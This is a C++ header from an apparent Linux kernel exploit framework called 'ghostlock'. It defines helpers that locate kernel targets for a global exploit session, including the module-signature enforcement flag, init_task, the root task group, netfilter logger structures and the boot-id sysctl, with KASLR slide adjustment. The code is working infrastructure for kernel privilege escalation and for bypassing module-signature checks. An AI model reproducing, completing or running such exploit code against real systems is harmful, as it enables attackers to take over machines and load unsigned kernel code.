#ifndef GHOSTLOCK_PROFILE_ACCESSORS_HPP
#define GHOSTLOCK_PROFILE_ACCESSORS_HPP

#include <cstdint>

#include "kernel/runtime_struct_offsets.h"

namespace ghostlock::profile {
    inline uint32_t kernelsnitch_collisions() {
        return symbol_u32(
            [](const kernel_offsets &v) {
                return v.misc.kernelsnitch_collisions.value_or(0);
            },
            4);
    }

    /* Optional module-signature gate target (`kernel.symbols.sig_enforce`).
     * 0 when the profile omits it (kernels without CONFIG_MODULE_SIG). */
    inline uintptr_t sig_enforce_image() {
        const kernel_offsets *values = ghostlock::session::g_exploit_session.profile.values();
        if (!values || values->offsets.sig_enforce == 0) return 0;
        return ghostlock::kernel::KIMAGE_TEXT_BASE + values->offsets.sig_enforce;
    }

    inline uintptr_t slide_nfulnl_logger() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_nfulnl_logger_image());
    }

    inline uintptr_t slide_loggers_0_1() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_loggers_0_1_image());
    }

    inline uintptr_t slide_random_boot_id_data() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_random_boot_id_data_image());
    }

    inline uintptr_t slide_init_task() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_init_task_image());
    }

    inline uintptr_t slide_root_task_group() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_root_task_group_image());
    }

    inline uintptr_t slide_sysctl_bootid() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_sysctl_bootid_image());
    }
} // namespace ghostlock::profile

#endif
